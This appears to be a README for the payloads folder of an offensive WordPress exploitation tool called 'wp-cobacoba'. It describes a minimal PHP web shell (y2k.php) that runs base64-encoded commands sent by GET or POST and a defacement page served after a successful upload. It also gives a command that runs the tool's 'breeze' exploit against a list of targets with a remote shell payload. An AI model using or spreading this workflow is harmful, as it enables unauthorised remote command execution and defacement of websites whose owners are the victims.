# payloads

| file | what it is |
|---|---|
| `y2k.php` | minimal php shell: `POST c=<base64 cmd>` or `GET ?c=<base64 cmd>`, prints output |
| `deface.html` | deface page served after a successful upload (swap for your own) |

both ship with the repo. the exploiter embeds its own copy at runtime, so these
are here for the `-mode exploit` payload flags and for the local php test bed:

```bash
bash tests/php/bed.sh test     # uses y2k.php + deface.html
```

drop your own shell in here and point at it:

```bash
wp-cobacoba -mode exploit -f list.txt -exploit breeze \
  -payload http://your.host/y2k.php
```
